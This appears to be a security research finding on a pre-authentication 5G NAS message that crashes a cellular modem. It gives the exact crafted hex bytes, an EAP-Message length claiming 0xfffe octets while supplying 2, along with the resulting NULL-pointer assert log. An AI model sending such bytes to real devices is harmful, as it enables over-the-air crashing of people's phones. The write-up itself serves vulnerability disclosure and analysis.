# 02 -- NULL pointer reaches `osa_mem_cpy` (PRE-AUTHENTICATION)

**Class:** NULL-pointer memcpy -> modem assert
**Key required:** NONE -- no security context exists yet  **Severity:** high (reachability)

## What it is

A NAS Authentication Request whose EAP-Message IE (IEI `0x78`, TLV-E) **declares 0xfffe
octets but supplies 2**. The length is taken at face value and a NULL source pointer
reaches `osa_mem_cpy`.

```
NAS      7e00560002000078fffe0101        (12 B)
         7e 00 56 = 5GMM / plain / Authentication Request
         78 fffe 0101 = IEI 0x78 EAP-Message (TLV-E), declares 0xfffe, supplies 2
DL-DCCH  28818fc00ac00040000f1fffc02020  (15 B, DLInformationTransfer wrapper)
```

## Observed

```
[ASSERT] TXAS_SystemAssert Modem Assert: MM Task  PS CP assert in file
         PS/sdi/osa/threadx/src/osa_threadx_mem_mgr.c line 267
         exp=osa_mem_cpy for NULL pointer
[ASSERT] Modem Assert Exception on core: 0
```

Evidence: `evidence/nas-nullcpy_osa_mem_cpy.txt`

## Reachability -- the strongest of the set

No key, no security context, and it lands **before authentication**: the crafted message
replaces the Authentication Request itself, the first DL-DCCH the network ever sends.
`kind="nas"` means pre-security, so there is NO cipher-key transform -- the bytes are
delivered literally (contrast finding 04).

## Why it was predictable

The emulator's **bit-reader OOB read counter = 0**. The lethal value (`0xfffe`) is carried
in the payload itself rather than picked up from a wild cursor. That property is what
separates the OTA-reproducible vectors from the ambient-memory-dependent ones.
